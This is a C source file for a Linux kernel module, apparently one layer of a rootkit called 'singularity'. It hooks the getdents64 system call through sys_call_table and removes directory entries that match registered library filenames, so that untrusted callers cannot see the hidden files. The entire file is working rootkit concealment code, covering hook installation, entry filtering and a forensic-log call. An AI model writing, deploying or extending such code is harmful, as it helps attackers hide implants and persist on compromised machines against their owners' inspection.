// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: getdents64 Directory Entry Filtering
 * 
 * CRITICAL LAYER - Directory enumeration is a primary way to discover
 * hidden files. Complete filtering of library filenames required.
 */

#include <linux/kernel.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include <uapi/asm/unistd.h>
#include "singularity_core.h"

// ============================================================================
// Directory Entry Filtering with Caching
// ============================================================================

static sg_syscall_fn_t orig_getdents64;

static bool dirent_matches_cached(const char *d_name, unsigned long *cache_idx)
{
	struct sg_entry *e;
	unsigned long irq_flags;
	bool matched = false;

	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		if (!(e->flags & HK_FLAG_GETDENTS))
			continue;
		if (strcmp(d_name, sg_basename(e->so_path)) == 0) {
			matched = true;
			if (cache_idx)
				*cache_idx = (unsigned long)e;
			break;
		}
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);
	return matched;
}

static asmlinkage long hooked_getdents64(unsigned long a0, unsigned long a1,
				 unsigned long a2, unsigned long a3,
				 unsigned long a4, unsigned long a5)
{
	long rc, pos = 0, total;
	void __user *dirent_user;
	char *kbuf;
	bool modified = false;
	struct sg_entry *matched_entry = NULL;

	if (!orig_getdents64)
		return -ENOSYS;

	rc = orig_getdents64(a0, a1, a2, a3, a4, a5);
	if (rc <= 0 || sg_entry_count() == 0 || sg_is_layer_disabled(6) ||
	    !sg_untrusted_caller())
		return rc;

	dirent_user = (void __user *)a1;
	kbuf = kvmalloc(rc, GFP_KERNEL);
	if (!kbuf)
		return rc;

	if (copy_from_user(kbuf, dirent_user, rc)) {
		kvfree(kbuf);
		return rc;
	}

	total = rc;
	while (pos < total) {
		struct linux_dirent64 *d = (struct linux_dirent64 *)(kbuf + pos);
		unsigned short reclen = d->d_reclen;

		if (reclen == 0 || pos + reclen > total)
			break;

		if (dirent_matches_cached(d->d_name, (unsigned long *)&matched_entry)) {
			long remaining = total - (pos + reclen);

			if (remaining > 0)
				memmove(kbuf + pos, kbuf + pos + reclen, remaining);
			total -= reclen;
			modified = true;
			sg_forensic_log(current->pid, "getdents64", "hidden_dirent", 0);
			continue;
		}
		pos += reclen;
	}

	if (modified && total > 0) {
		if (copy_to_user(dirent_user, kbuf, total))
			total = rc;
	}

	kvfree(kbuf);

	/* All records hidden: 0 would read as end-of-directory. */
	if (total == 0)
		return orig_getdents64(a0, a1, a2, a3, a4, a5);

	return total;
}

int l6_getdents_install(void)
{
	if (!g_syms.sys_call_table)
		return -ENOENT;
	return sg_install_hook("l6_getdents", SG_HOOK_SYSCALL,
			       (void *)(long)__NR_getdents64,
			       hooked_getdents64,
			       (void **)&orig_getdents64);
}

void l6_getdents_uninstall(void)
{
	sg_uninstall_hook("l6_getdents");
}